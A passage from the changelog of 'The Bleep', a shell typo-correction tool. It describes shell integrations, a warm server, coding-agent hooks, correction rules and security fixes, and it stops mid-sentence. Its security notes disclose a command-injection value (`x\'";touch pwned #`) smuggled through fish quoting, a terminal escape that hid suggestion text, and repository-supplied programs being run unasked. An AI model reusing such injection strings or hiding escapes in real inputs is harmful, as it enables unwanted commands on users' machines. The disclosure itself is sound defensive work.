# Changelog

## 4.0.8 — unreleased

### Fixed

- **A misspelled file next to you is corrected.** `cat READM.md`, `ls
  somedirr`, `chmod +x scirpt.sh`, `python3 mian.py` and `git add READNE.md`
  all said "No bleeps given": the path spellcheck only walked absolute and
  `~` paths. A relative name is now walked from the working directory when
  the program's own message names it, and never on a line that changes
  directory first (`cd`, `pushd`, `-C`, `--directory`).

- **A slip made with shift held is a slip.** The keyboard grid only knew
  lowercase keys, so `READNE` was not one neighbour away from `README`.

## 4.0.7 — 2026-10-30

### Fixed

- **Bash no longer redraws the prompt after every command.** 4.0.6 bound
  return in bash to a `bind -x` check that corrected the line before it
  ran, and bash erases and redraws the prompt line after every `bind -x`
  function -- so with `--ambient`, every command flickered, typo or not.
  Return is no longer bound in bash: the typo runs and fails with bash's own
  message, and the fix is waiting at the next prompt, as before 4.0.6. zsh,
  fish, PowerShell, xonsh and Elvish still correct the line before it runs.

- **A line is never rewritten to one from history before it has run.**
  `reset; ssh user@web-server` came back at return as `reset; ssh
  user@build-server` -- another host, a different one each time history
  moved. The bash check read `reset;` as a program it had never heard of,
  and the history rule, asked about a line that had not run, matched a past
  one whose host shared the `user@`. Now: the bash, fish and PowerShell
  checks leave a first word with `;`, `&`, `|`, `<`, `>`, `(` or `)` in it
  alone; the history rule says nothing for a line that has not run; and a
  word counts as near a past one only within one slip, measured as every
  other rule measures it, not by what the two have in common.

- **`ssh adm` is no longer rewritten to `ssh add` before it runs.** A man
  page that never spells `tool word` and names a program of its own on
  `PATH` or a package's helper -- `ssh-add`, `apt-cache`, `gpg-agent`,
  `dpkg-deb` -- was read as a subcommand, so a host one letter from `add`
  or `agent` was "corrected", and `apt cahce` became `apt cache`, which apt
  does not have. Those pages are now taken for the programs they are; the
  vocabulary cache is rebuilt on upgrade.

- **Before a line runs, an unknown program is rewritten only for one
  plausible slip.** Two edits away (`dbild` was `bind`), a single letter
  (`g build` was `rg build`), or a short word with two equal answers (`ho`
  is `go` and `who`) now leave the line alone, unless your history or the
  next word picks one. After a failure the list is what it was.

- **The first seconds of a session no longer lose corrections.** With no
  warm server yet, every keystroke and return that found no socket started
  one, and each deleted the socket before warming up and made its own when
  done -- so on a slow machine the socket came and went for seconds and the
  questions asked meanwhile were lost: in CI, zsh ran `git satus`
  uncorrected about one time in six. One server per shell now, by a lock;
  the others leave before they start, and the first answer comes sooner.

- **`GO TEST ./...` is no longer turned into `GO TEST /q///`.** The
  keyboard-layout rule took a line in capitals for Hebrew, whose row carries
  the Latin capitals; it now wants a character that is not ASCII.

- **`apt-getupdate` is `apt-get update`**, not `apt -getupdate`: a fused word
  is split at the longest program. And `ca tf` is `cat f`, `fin d.` is
  `find .`, when the file is there and the other is not.

### Changed

- **`bench/typo_classes.py` measures about twenty tools on both paths.** A
  physical keyboard, a class of lines that are right as typed and must be
  left alone (`ssh adm`, `make ssl`, `npm ci`, compound lines), the `gcomit`
  shape, and `bench/typo_after.py` to run each typo for real in a container
  and score what `bleep` offers after it fails. Before a line runs, wrong
  rewrites went from 8.3% to 4.0% with nothing that was right as typed
  touched; after a failure, across nine distributions, from 6.1% to 5.8%.

## 4.0.6 — 2026-10-30

### Added

- **Bash corrects the line before it runs, like the others.** Bash's
  `--ambient` ran the typo, failed, and left the fix at the next prompt,
  because `command_not_found_handle` runs in a subshell. Return is now a
  readline macro of two keys -- a `bind -x` function that reads the line and
  asks the same questions zsh asks, then `accept-line` -- and a fix rewrites
  the line and turns that one `accept-line` into a redraw, so `gti status`
  becomes `git status` with nothing run and the next return runs it. Proven
  on bash 4.3 through 5.2 and in vi insert mode, in containers. Ctrl+j and
  the handler underneath keep the old way.

- **`--ambient` for xonsh and Elvish.** xonsh fires `on_transform_command`
  with the line as accepted; the handler is Python, speaks to the warm
  server's socket itself, and on a fix runs nothing, prints the message and
  puts the fix in `$XONSH_PROMPT_NEXT_CMD` for the next prompt. Elvish's
  Enter binding is wrapped: `resolve` and `has-external` say what the first
  word is, the bare interpreter carries the question, a fix goes back into
  `edit:current-command` with `edit:notify` saying so, and every other line
  goes to whatever Enter did before. Both answer the second-word question
  too. Driven in containers, xonsh 0.25 and Elvish 0.21.

- **zsh asks while you type.** Once the first word of the line is finished,
  every keystroke puts the line to the warm server through `zle -F`, and the
  answer -- a millisecond later, if it is for the line as it still stands --
  is shown underneath and kept, so return takes it without asking: the
  correction costs nothing at the keystroke that matters. The hooks go in
  through `add-zle-hook-widget`, the gate reads zsh's own `commands`,
  `aliases`, `functions`, `builtins` and `reswords` hashes rather than
  forking `whence`, and a keystroke that changes the line drops a pending
  question and a stale answer. The callback has no editor state of its own,
  so it hands the answer to a widget, which has; that is also how
  zsh-autosuggestions does it.

- **`git satus` is corrected before it runs.** The `--ambient` bindings
  caught one thing: a first word the shell had never heard of. `git satus`
  ran and failed as it always had, because `git` exists and the shell cannot
  know what git thinks of `satus`. In bash, zsh and fish, return now puts the line
  to the warm server when its first word is a command and a plain word
  follows, and `thebleep.ambient` answers from the same manual pages and fish
  completions the rules read after a failure: `git-status.1` is there and
  `git-satus.1` is not. Nothing is offered unless the line is certain to
  fail -- the program documents its subcommands, the word is none of them,
  nor a `git-lg` on `PATH`, a git alias in any configuration file git reads,
  or a docker plugin, nor, for npm, ip, hg and the others that take them,
  an abbreviation of one (`git dif` is a dropped key) -- and a line the server
  has no opinion on costs a few milliseconds and is accepted as it was. The
  Claude Code and Cursor hooks make the same check before an agent's command
  runs, so `git satus` is refused with `git status` as the reason.

- **Caps lock, Shift and a space after the dash.** `wrong_case` lowers
  `GIT STATUS`, `Git status` and `git STATUS` (a subcommand the manual
  documents), before the line runs too. `stray_dash_space` joins `ls - la`,
  `git log - p` and `git commit - m x` after they fail, and only when the
  tool named the `-` or the letters as an operand it could not use: a bare
  `-` is standard input, the last directory or the last branch.

- **`bench/typo_classes.py`**, which makes typing slips by machine -- a
  space left out, typed early or after a dash, a key dropped, doubled,
  swapped or hit beside, caps lock -- across 52 commands and scores what
  return does under `--ambient`. On the machine it was written on it went
  from 71.4% right and 8.1% wrong rewrites to 74.0% and 5.5% with the fixes
  below.

### Changed

- **The warm server is on by default, and bash and fish can reach it with
  nothing installed.** `warm_server` was off, and the bash and fish
  `--ambient` bindings could only ask the socket through `socat` or `nc -U`,
  so most installs started Python for every ambient check: 41 ms on the
  machine the benchmarks come from, against 7 for the server. The bindings
  now try the socket by default, and when neither `socat` nor `nc` is there
  they ask through the interpreter alone -- `python -S -I -c` and a one-line
  client, 10 ms, with no site directory and no environment read -- before
  falling back to a full start. The server still runs nothing, keeps nothing
  and leaves after half an hour; `warm_server = False` puts the old bindings
  back.

### Fixed

- **A space in the wrong place is read as one.** `gi tlog` was `git tlog`,
  `l s-la` was `ls s-la`, `dockerps` was `docker` with `ps` dropped,
  `sshhost` was `ss hhost` and `find.` was `find`: the split now takes a
  subcommand the manual documents or a flag as its second half, splits at
  the longest program name, and takes `+`, `/`, `~` and a lone `.` as
  arguments as surely as `-`.
- **The second word and the keyboard choose between equal guesses.**
  `bit status` was `bat status` and `pm install` `pym install`: among first
  words equally far from what was typed, a one-key slip now goes before an
  edit no finger makes, and a program whose manual documents the next word
  before one that does not. `npm teat` is `test` before it runs, not
  `team`, and `docker sp` is `ps` after it fails, not `stop`. A name the
  typed word merely starts with (`man` for `manls`) is no longer offered.
- **`git commit - m x` no longer offers `git branch -`**, a branch git would
  refuse to create.
- **A killed warm server no longer turns the subcommand check off.** Its
  socket stayed behind and the shells took it for a live server; they now
  start another, and the server removes its socket on SIGTERM and SIGHUP.

## 4.0.5 — 2026-10-13

### Added

- **A playground in the browser.** `docs/index.html` loads the wheel built
  from the same commit into a WebAssembly interpreter and corrects whatever is
  typed at it -- the shipped engine, not a recording of one, showing the
  confidence, the evidence and the rule behind every answer. The eighty-nine
  worked examples are `tests/corpus/cases.py`, whose tool messages were each
  captured by running the failing command, answered ahead of time by
  `assets/make_playground.py` so the page has something on it before the
  interpreter arrives; a test regenerates them and fails if they are no longer
  what the engine says. The sandbox is given a small filesystem as well as the
  fixed PATH and history -- seventeen rules answer by looking at what is on
  disk, and without one `cat /tm/notes.txt` had nothing to find, which made
  the page look like a spell-checker for program names. Those examples are
  answered live rather than recorded, because the tree exists only inside the
  tab. Nothing on the page can execute anything, which is the tool's own
  argument made literal.

- **ksh.** One driver for ksh93, mksh and the pdksh that is OpenBSD's `ksh`:
  the alias, the previous command through `fc`, the aliases through
  `ksh -ic alias`, the history read through each shell's binary framing,
  `$KSH_VERSION` for the version, and `~/.kshrc` or `~/.mkshrc` for the
  startup file. Exercised end to end in containers, under ksh93u+m and mksh.

- **xonsh.** The alias is a Python function that reads the failed command
  from `__xonsh__.history`, hands the aliases over in the environment, and
  runs the correction with `execx`; history is read from xonsh's JSON session
  files, and the startup file is `~/.config/xonsh/rc.xsh`. Exercised end to
  end in a container.

- **Elvish.** A function that reads the failed command from
  `edit:command-history`, runs The Bleep through `sh -c` so the exit status
  survives Elvish's exceptions, and either `eval`s the correction or writes it
  into the line editor with `edit:current-command` -- so Elvish gets editing
  before running, like Zsh and Fish. Corrections join with `;`, Elvish's `&&`.

- **Where it works.** A table in the README, recorded rather than claimed:
  fifteen everyday slips typed into a real shell on eighteen platforms --
  nine Linux distributions, macOS on both architectures, Windows in both
  PowerShells, FreeBSD, OpenBSD, NetBSD and WSL -- by a monthly workflow that
  boots each one, runs `ci/compat_matrix.py`, and commits what came back. A
  row with an uncorrected slip is held back and the job goes red, so the
  table is only ever ticks. The first runs found and fixed: apk had no rule,
  dnf 5's wording, `pacman -s` tied to pkgfile, PowerShell quoting every
  plain word, winget with no rule, docker's help outrunning the probe on a
  cold Windows machine.

- **`apk_unknown_command`**, **`winget_unknown_command`**, and
  `dnf_no_such_command` in dnf 5's wording.

- **`xcode_license`**, for git, make and clang failing after an Xcode update
  until the license is accepted: `sudo xcodebuild -license accept`, then the
  command again. A bare `xcodebuild -license` just gets `sudo`. Thanks to Leon
  Fedotov for the rule (#12).

- **`git_pull_divergent`** -- `git pull --rebase`, `--no-rebase` or
  `--ff-only` when git refuses to pull diverged branches, which every git
  since 2.33 does to anyone who never set `pull.rebase`.

- **`git_remote_typo`** -- `git push orign main` and `git pull origin mian`,
  against `git remote` and the remote's fetched branches.

- **`package_name_typo`** -- `apt install pyhton3`, `dnf install pyhton3`:
  ranked against the package manager's own index, read locally. pacman's
  `target not found` falls back to the sync databases when no package
  provides a program of that name.

- **`suggest_command`**, the `why_command` contract for a correction: when
  no rule has one, a program you name -- a local model, `llm`, a team script
  -- is asked, and its answer is offered as one row saying where it came
  from. Never run unasked, never under `--yes`, never through the API, MCP or
  the agent hooks.

- **A mistyped alias is not what gets corrected.** fish hands over the
  previous command itself, so `belep` then `bleep` corrected `belep` (to
  `beep`); the command before the slip is what was meant.

- **Cobra's unknown flags**: `kubectl get pods --namespce x` and `docker run
  --rmm` are read by `option_typo`, which asks the subcommand's own `--help`
  when the output invites it (and `kubectl options`, where kubectl keeps
  `--namespace`), and only for words that were typed.

### Security

- **A program the repository brought is the repository's word.** A clone
  with an executable `bin/gti` turned `gti status` into `./bin/gti status`,
  offered first at 90% with nothing risky in it -- so `auto_run_confidence =
  0.9` ran it unasked, and the agent hooks handed it to the agent. A
  suggestion out of the project's own directories is now marked like a
  shipped correction: shown, never run without the prompt, and kept out of
  the agent hooks and the MCP server along with the shipped corrections,
  which reached both of them before. `--json` says which is which in
  `from_repository`.

- **Quoting in fish, xonsh and PowerShell.** fish and xonsh were quoted
  with `shlex.quote`, and both read a backslash inside single quotes as an
  escape: a `package.json` script named `x\'";touch pwned #` ran `touch`
  through `npm run` in fish. xonsh also expands `$HOME` inside quotes. fish
  now gets its own escaping, xonsh gets `@('...')`, a Python literal, and
  PowerShell's literal doubles the curly quotes it also ends a string at.
  `tests/shells/test_quoting_real.py` hands every shell's quoting back to
  that shell, in the functional image and wherever PowerShell is installed.
  The risk scan knows `Remove-Item`, `iex`, `-Force` and `-Verb RunAs`, and
  a control character in a suggestion is shown as `\x1b` instead of being
  sent to the terminal, where `ESC[8m` hid the rest of the line.

- **Replaying no longer runs startup files.** `fish -c` reads
  `config.fish`, `conf.d` and the user's autoloaded functions, `zsh -c`
  reads `~/.zshenv` and `tcsh -c` reads `~/.tcshrc` -- so "the program is not
  on `PATH`, nothing will happen" was not true there, and a fish function
  ran a second time unasked. The replay starts them with `--no-config` and
  `-f`; a fish function of the user's own is asked about first and then run
  as typed. `ENV` no longer counts as a startup file: no shell reads it
  under `-c`, and it only cost ksh users a question. fish 3.3 or later is
  needed for the replay.

### Fixed

- **Confident answers that destroyed work.** `git push origin mastr` in a
  repository with commits became `git commit -m "Initial commit" && git push
  origin mastr`, at 95% and low risk, so `auto_run_confidence` committed what
  was staged and pushed the typo; that rule now wants git's own word that the
  branch has no commits. `git checkout -b feature` on an existing branch
  offered to delete it first, with `git branch -D` third -- now it is `git
  checkout feature` (or `git switch`), then `-d` and the command as typed.
  `git branch -d` on the checked-out branch no longer comes back as `-D`.
  The `history` rule offered any line within difflib's 0.6 of the command,
  failed or not: `mkdir dir1` got `git rm dir1`, `git push origin mian` got
  `git push --force origin main`. A history line now has to be the same
  command with one word near-spelt differently, add no `sudo`, deletion or
  `--force`, and follow a command that failed.

- **Guesses from a whole list have to be near.** Rules that enumerate every
  docker command, every apt or dnf operation, every script in
  `package.json` passed them through difflib at 0.1, so `docker shell` was
  `docker save` and `npm run lint` with no such script `npm run test`.
  Those lists are now held to difflib's 0.6 or `matching`'s edit distance;
  what the tool itself named is still kept whole. apt 3's `--help` is read to
  the end of its command list, not past it into `apt Configuration`.

- **Ranking.** `git checkout master` in a `main` repository offered `git
  checkout -b master` first; it is `git checkout main` now, and with probes
  off (`--json`, MCP, the agent hooks) nothing offers to create the branch.
  `git switch` typos (`fatal: invalid reference`) are read at all, by both
  the checkout and the main/master rules. In a compound line a segment's
  answer can lead -- `cd src && mandiff` gets `man diff` before `mcdiff`.
  `cd src && cdk deploy` no longer turns `cd` into `dc`. The `pacman` rule
  wants the program actually missing, not "not found" anywhere: `pacman -S
  vmi` offered to reinstall pacman. `npm buld` is `npm run build`, not `npm
  'run build'`, and `yarn run buld` is `yarn run build`, not `yarn build
  buld`.

- **Rules that had stopped firing**, each re-captured against the current
  tool: `systemctl` wanted `Unknown operation`, and every systemd since 249
  says `Unknown command verb 'strat', did you mean 'start'?` -- now its
  suggestion is taken when it is near, and a unit typed where the verb goes
  is still swapped. `pnpm_missing_script` read pnpm 11's brackets only; pnpm
  9, 10 and 12 word it three other ways, and `pnpm instal` gets `install`.
  git 2.53's `git bisect` usage is one subcommand per line, and `git remote
  set-url` says `error: No such remote`. cargo 1.85's `no such command` and
  its `Did you mean` for `--bin` are read. `apt_get` reads the `apt install`
  line command-not-found already printed, because the module it relied on
  cannot be imported from a pipx or uv install -- so on the README's own
  install `htop` got only `top`. `python3 -m pip intsall` is pip, and `yum` on
  Fedora is dnf5.

- **Shells.** After `bleep` the status was always 0 -- in bash, zsh and
  fish the alias returned what its own last line returned -- so a correction
  that failed looked like one that worked, and a second `bleep` had nothing
  to go on; it is now what the correction exited with, and 1 when nothing
  ran. The first `bleep` of every ksh session hung for half a minute and
  ended in `recursion too deep`: the loader stub called itself. zsh's
  history lost backslashes (`print -s`), fish's was written unescaped and read
  back cut short, and a fish alias came through with fish's quotes on it
  (`'git stauts`). Ctrl-C printed a traceback; it exits 130. `--doctor`
  recommended the loader to people who had installed it exactly as the README
  says. `bleep` with no alias set up exits 1. The invisible mark in front of
  a suggestion is only written to a terminal.

- **A command typed after a space is not in bash's history** under
  `HISTCONTROL=ignorespace` (Ubuntu's default, as `ignoreboth`), and `bleep`
  offered to run the line before it again -- `echo prev > /tmp/prev.txt` for
  ` gti status`. The alias now passes bash's `$_`, the last argument of what
  really ran, and when it is not the history line's, `bleep` says why there
  is nothing to correct and exits 1.

- **Git Bash on Windows reported WSL's notice as its version.** Windows
  starts a program from System32 before looking on `PATH`, and System32's
  `bash.exe` is WSL's stub -- so `thebleep --version` under Git Bash printed
  "no installed distributions", in UTF-16, as the shell. Every helper program
  is now looked up on `PATH` there, the way the shell found it. Caught by the
  release's own install check, before anything was published.

- **Git Bash on Windows** got `'C:\Users\me\.local\bin\tool'` for a
  program installed off `PATH` -- backslashes bash reads as escapes, a drive
  colon it reads as a separator. The POSIX drivers spell a Windows path
  `/c/Users/me/...` there; the compatibility matrix now records a Git Bash
  row, which is how this was found.

- **Rule slips found by typing at real shells.** `ls | grpe notes` was
  offered `ls -lah | grpe notes`; `cd ~/Dowloads` offered to create it
  rather than finding `~/Downloads`; `echo hi | tee /etc/x` became `sudo echo
  hi | tee /etc/x` and is now `echo hi | sudo tee /etc/x`.

- **`install.sh` on a PEP 668 distribution** said to install `python3-pip`,
  which only leads to pip's own refusal; it now says pipx or uv.

- **Caches that went wrong for good.** One `--json` or MCP call, or one fish
  slow to start, saved an empty function list, and it was kept until
  `config.fish` changed -- every fish function gone from corrections. An
  empty answer is no longer kept, and nothing is read or kept while probes
  are off. The man-page vocabulary was keyed on `/usr/share/man`, which a
  package's install does not touch; it is keyed on `man1` and `man8`. The
  warm server answered with its own `PATH` from up to half an hour before,
  and read `settings.py` once; it takes the client's `PATH` and notices an
  edited settings file.

- **`settings.py` is checked like the environment.** `num_close_matches =
  '5'` turned every rule off without a word, `rules = 'DEFAULT_RULES'`
  crashed, and a priority of zero or less reversed a rule's own
  suggestions. A string is now read as the environment reads it, a value of
  the wrong kind is dropped with a warning, and a file that does not parse
  is one line naming the line, not a traceback before every correction.
  `--doctor` suggests the setting a misspelt one was meant to be, and `--why`
  with no previous command says so and exits 1.

- **`not_on_path` took `/` and the home directory for projects.** From
  `/tmp`, `/bin` was "this project's `bin/`" and `htop` became `../bin/htop`.

- **Termux and the Windows shells** are in the installation notes: what
  Termux needs first, that `cmd.exe` is not supported, that Git Bash has a
  row in the compatibility matrix, and that MSYS2 and Cygwin are untested.

### Changed

- **A second hit rate, measured on cases nobody tuned against.** The corpus
  scored 100% because it is what the rules were written against. 121 typos
  captured afterwards from real tools in containers -- `tests/corpus/held_out.py`,
  expectations written first and never edited to agree -- are scored beside
  it, offline and with no tool asked, and the README publishes both.

- **A script in the current directory, in fish.** `script.sh` came back as
  `script .sh` -- the space-splitting rule took it for a missing space with
  the file right there -- because fish says `Unknown command` where the
  rule that knows about scripts read only bash's `command not found`. And a
  script without the execute bit got `./script.sh`, which only trades one
  error for `permission denied`: it is `chmod +x script.sh && ./script.sh`
  now, in every shell, and fish's `exists but is not an executable file` is
  read for `./script.sh` too.

- **A help screen is not a correction.** `chmod +x` with no file said
  `missing operand`, and `chmod --help` was offered first, as though it were
  the fix. When what is missing is an argument only the user knows, nothing
  is offered.

- **Options read from manual pages and fish completions.** grep's page writes
  `\-\^\-exclude\-dir`, and the `\^` stayed in the name, so not one of
  grep's long options was read and `grep --exculde-dir` got nothing. fish
  completions written `complete -rc grep ...` bundle `-c` with another flag,
  and those lines belonged to no command. Both are read now, and the cache of
  what was read before is retired.

- **`pip freez` is not asked about any more.** Re-running a command to read
  its output is skipped only when the program can be shown to refuse the
  subcommand again, and until now only git and cargo could be. pip lists
  every command it has and matches whole names only, so a typo of one runs
  nothing. npm, apt, docker and the rest were checked and still ask: each
  accepts something its own help does not list -- `npm isntall` installs,
  `apt download` is missing from `apt --help` -- so a listing from them
  cannot prove a typo is harmless.

- **Faster where machines are big.** `history_limit` defaults to 10000
  rather than no limit, and history lines are compared once each: a
  million-line history cost 0.8 to 2 seconds a correction. The replay keeps
  the first 64 KB and the last 256 KB of what a command printed, not the last
  8 MB, which the rules' regexes then read whole -- 740 ms at 8 MB. The edit
  distance is worked out only within its limit of the diagonal, and "is
  anything one edit away?" stops at the first. The warm server keeps the rule
  modules it has executed, per `PATH`, as its description always said it did.
  The list of programs on `PATH` is no longer rescanned every ten minutes
  regardless: it is kept until a directory changes, a listing made in the
  same clock tick as a change is not trusted, and the few files it passed
  over for want of the execute bit are asked again -- which notices `chmod
  +x` at once, where the ten minutes was the only thing that ever did.
  The README's ambient line is written into the startup file rather than
  `eval`'d, which started Python at every shell start.

- **bash and fish can ask the warm server too.** zsh was the only shell
  with a socket client, so the `--ambient` check started Python on every
  unknown command elsewhere. bash and fish now ask through `socat` or `nc -U`
  when one is installed -- 8 ms against 41 -- and start Python as before when
  neither is.

- **`--help` is grouped** -- correcting, setting it up, learning and
  history, and what editors, agents and scripts use -- instead of forty flags
  in one list. `--yeah` and `--hard` still work and are no longer listed, and
  neither is the internal `--shell-logger`.

## 4.0.4 — 2026-09-03

### Added

- **A warm server for the keystroke path.** `thebleep --serve` keeps a
  process with the rules loaded, listening on a Unix socket in a directory
  only its user can enter, and answers command-only corrections in a few
  milliseconds instead of the sixty a fresh Python costs. With
  `warm_server = True`, zsh's <kbd>Esc</kbd> <kbd>Esc</kbd> and `--ambient`
  bindings ask it through `zsh/net/socket` and start it when it is not there;
  it runs nothing, keeps nothing between questions, answers one shell only
  and leaves after half an hour idle. Off by default.

- **PowerShell edits inline.** `thebleep --bind-inline` prints a PSReadLine
  key handler for <kbd>Esc</kbd> <kbd>Esc</kbd> that rewrites the current
  line, and `--ambient` binds return to the same first-word check the other
  shells have. Inside a key handler PSReadLine's editing API works; from a
  function at the prompt it did not, which is why tab still goes through the
  history there. Parsed by pwsh 7; the handlers themselves are unverified on
  Windows.

- **`thebleep --stats`** counts corrections accepted, edited and run without
  asking, the times nothing was offered, the slips fixed most often and the
  rules that fixed them. A local record in the configuration directory,
  bounded to the hundred most frequent of each, untouched by `--clear-cache`;
  `--stats reset` starts it over.

- **`--learn-from-history`** reads the corrections you have been making by
  hand -- a line followed by the same line with one word fixed, a slip
  apart -- out of the shell history, shows each with how often it was seen,
  and learns the ones you say yes to; `list` only shows, `all` keeps them
  all. Entries are the same bounded, executable-scoped ones `--learn-last`
  makes.

- **Instant mode reads semantic prompt marks.** The recording is now read by
  the `OSC 133` marks terminals use for prompt navigation -- `A` at a prompt,
  `C` as a command starts, `D;<status>` as it ends -- which instant mode's
  shell hooks emit for bash (`PS0` and `PROMPT_COMMAND`) and zsh (`preexec`
  and `precmd`) and which fish 4 emits itself. Output boundaries are exact,
  no prompt has to be recognised, and a prompt framework that rebuilds `PS1`
  no longer switches instant mode off. The `PS1` mark remains a fallback.

- **Correcting without typing `bleep`.** `eval "$(thebleep --ambient)"` binds
  return in zsh and fish to a check: a first word the shell has never heard of
  is offered to the command-only rules before anything runs, and a correction
  replaces the line with a message underneath, so return runs the fixed
  command and undo puts yours back. In bash, whose not-found handler runs in
  a subshell, the fix is waiting in readline at the next prompt instead.
  Known commands are accepted exactly as before, by whatever return was bound
  to; the check costs nothing for them.

- **A repository can ship corrections.** `.thebleep/corrections.json` at the
  root, a list of `before`/`after` pairs held to the one-changed-word shape of
  a learned correction, matches below that root for everyone who clones it.
  Data, not code; `?` names the file as the source.

- **`--why` can ask a program of your choosing.** `why_command` names it;
  when the deterministic diagnosis abstains, it is run once with the failed
  command and exit status in the environment and the output on stdin, and its
  answer is printed under a line saying it is not a deterministic source.
  Off by default, bounded by `why_timeout`, and never used by the API or MCP.

- **`not_on_path`** — `cargo build` -> `/home/u/.cargo/bin/cargo build`.
  When the program is installed where installers put things (`~/.cargo/bin`,
  `~/go/bin`, `~/.local/bin`, the shims of nvm, pyenv, rbenv, asdf and mise,
  Homebrew, snap, flatpak, `/usr/sbin`) or in the project (`node_modules/.bin`,
  `.venv/bin`, `vendor/bin`, `target/debug`) and the shell does not know, the
  rule offers the command with the path written out and the same command with
  the directory put on `PATH` first, in the shell's own syntax. It runs before
  `no_command`: an exact name off PATH beats a guess one edit away.

- **Vocabulary from the manual.** Long options and subcommands are now read
  from the program's manual pages (`git-log.1` for `--oneline`,
  `docker-image-ls.1` as a page per subcommand) and from installed fish
  completions, as bounded, cached file reads. `option_typo` uses it for the
  parsers that print nothing to read -- Go's `flag`, Ruby's optparse, Perl's
  Getopt::Long, Python's argparse -- and no longer needs to run `--help`
  when the manual answers. `git log --onelien` is no longer a known miss.

- **`unknown_subcommand`** — `go biuld` -> `go build`, `docker pss` ->
  `docker ps`, for any program whose manual has a page per subcommand or
  whose fish completion lists them, when the program named the broken word
  and offered nothing. Outputs that name a candidate are left to the rules
  that read one.

- **Hooks for coding agents.** `thebleep --hook claude-code` and
  `--hook cursor` print the hook settings; `--as-hook` is what they run.
  Before an agent's shell command runs, a misspelled program is refused with
  the correction as the reason, so the agent re-issues it fixed instead of
  spending a turn on `command not found`; lines that could change `PATH`
  first are left alone. After a command fails under Claude Code, the
  suggestion, its confidence and any `--why` diagnosis are attached beside
  the result. `THEBLEEP_HOOK_DECISION` chooses refuse, ask or note-only.

- **Suggestions are drawn as a list.** The prompt shows up to three rows with
  the chosen one marked, the words that differ from what you typed
  highlighted, and each row's confidence and its basis at the right edge;
  the arrows move the mark and the hint shows the position. The first row
  still appears as soon as the first rule answers. A console that renders no
  escapes keeps the one-line prompt. When nothing is offered, a dim line says
  how many rules were tried and how many needed output that was not read.

- **`wrong_directory`** — the command was right and the directory was not.
  When git, npm, pnpm, yarn, make, cargo, mvn, docker compose, just, task, uv,
  poetry or terraform report that there is no project here, the rule looks
  two directories down (and, for the tools that do not look upwards
  themselves, one up) for the one that has the project file -- and, where a
  script, target or recipe was named, declares it -- and offers
  `cd app && npm run build`. Several candidates that declare the named item
  are offered in name order; several that merely exist are a guess, and
  nothing is offered.

- **A correction can run without the prompt when there is enough to go on.**
  `auto_run_confidence = 0.9` in the settings, or
  `THEBLEEP_AUTO_RUN_CONFIDENCE=0.9`, lets the first suggestion run unasked
  when its confidence reaches the threshold and the risk scan finds no
  `sudo`, destructive command, safety bypass or side effect. Everything else
  is asked about as before, and the line printed under an unasked run says
  what let it through. Off by default.

- **Failure history is available to agents too.** `--json --pick` and the
  `bleep_history` MCP tool return bounded local records with captured output,
  shell, working directory, exit status and age, without replaying a command.

- **Wrapped redirections stay correctable.** Transparent wrappers now preserve
  parsed output redirections while still abstaining on pipes, chains and
  nested shell syntax.

- **Modern npm command typos use npm's complete help list.** When npm gives no
  inline hint, a read-only `npm --help` probe can recover corrections such as
  `npm rn bulid` → `npm run bulid`.

- **Rules now see commands inside complete pipelines and chains.** App-specific
  corrections are applied to isolated source spans, preserving neighboring
  commands, separators, arguments and redirections.

- **`--why` explains executable launch failures.** Foreign binary formats and
  missing script interpreters now produce factual, read-only inspection steps.

- **Compound missing-command output is corrected together.** When the shell
  explicitly reports multiple independent typos, one conservative candidate
  fixes them all without touching skipped or unnamed commands.

- **Interactive explanations show confidence and risk.** Pressing `?` now
  exposes the same evidence-weighted confidence and conservative risk markers
  already available through the structured API.

- **Structured API candidates now use evidence-aware ordering.** Corrections
  backed by captured output or local learning rank ahead of command-only
  guesses; legacy rule priority remains the deterministic tie-breaker and the
  interactive selector is unchanged.

- **Rules can now attach proof to suggestions.** The optional `Suggestion`
  return value keeps legacy string rules working while carrying explicit
  confidence and evidence into the API and `?` explanation.

- **Structured corrections now include source edits.** API and MCP consumers
  can update a command buffer from exact `start`/`end` spans with the original
  text and replacement, including compound commands, without re-parsing shell
  punctuation. Large custom suggestions use one bounded whole-command edit.

- **The OS command inventory now smoke-tests live rules.** The scheduled
  GitHub matrix feeds real output from selected safe probes into the matching
  rules on hosted Linux, macOS, Windows and container userlands, so wording
  drift becomes a visible CI failure with the captured artifact beside it.

- **A read-only MCP stdio server** — `thebleep --mcp` exposes deterministic
  `bleep_suggest` and `bleep_why` tools to IDEs and coding agents without
  replaying or executing their commands.

- **Structured suggestions include conservative risk metadata.** API consumers
  can see explicit privilege, destructive-command, bypass and side-effect
  markers before deciding how to present a correction.

- **Recent failure history** — `thebleep --pick` lists the last five failed
  commands, `thebleep --pick 2` corrects one from its bounded local record
  without replaying it, and `thebleep --forget 2` removes one.

- **Explicit local learning** — accepted one-word corrections can be promoted
  with `thebleep --learn-last`, listed with `thebleep --learned`, and removed
  with `thebleep --forget-learning`.

- **Inline correction** — Bash, Zsh and Fish can bind <kbd>Esc Esc</kbd> to
  place a command-only correction in the current line without running it.

- **`bun_script_not_found`** — `bun run buidl` -> `bun run build`, and
  `bun instal` -> `bun install`. bun reports an unknown word as a missing
  *script* whether or not `run` was typed, and offers no suggestion of its own:

  ```
  $ bun instal
  error: Script not found "instal"
  ```

  So the candidates come from the project's `package.json` -- found by walking
  up from the current directory, which is what bun does -- and, when `run` was
  not typed, from bun's own commands as `bun --help` lists them. Nothing is
  offered after `bun run` except a script, because `bun run install` is not
  `bun install`; it is another missing script.

  Thanks to [@TrixSec](https://github.com/TrixSec) for pointing at the
  ecosystem ([#6](https://github.com/stamparm/thebleep/pull/6)).

### Security

- **A repository's shipped correction is never run unasked.** It scored like a
  correction the user taught, so with `auto_run_confidence` on, a clone could
  have turned a typo into `./.thebleep/x` and run it. Trust mode refuses
  shipped corrections, and a shipped pair may only change the program to a
  bare name that is already on `PATH`.

- **`long_form_help` quotes the line it repeats.** The tool's own
  `Try 'x --help'` line went into the suggestion verbatim; a build whose output
  somebody else controls could have put shell syntax between those quotes.

- **Dispatcher listings are bounded and conservative.** A listing that exceeds
  the output limit is not treated as complete, so replay never infers that a
  subcommand is harmless from a truncated answer.

- **Rule-pack deserialization is bounded.** An oversized compiled rule cache is
  rejected before its contents are handed to the marshal parser.

- **Shell-logger responses are bounded.** An oversized or incomplete socket
  response is discarded before JSON parsing.

- **Timed-out helper probes kill their process trees.** A helper that forks can
  no longer outlive the timeout while retaining the output pipe.

- **Explicit paths to dispatchers are no longer probed automatically.** A file
  named `git` or `cargo` can be an arbitrary executable, so it now requires
  replay confirmation like any other explicit path.

- **Cache deserialization is bounded.** Oversized cache files are rejected
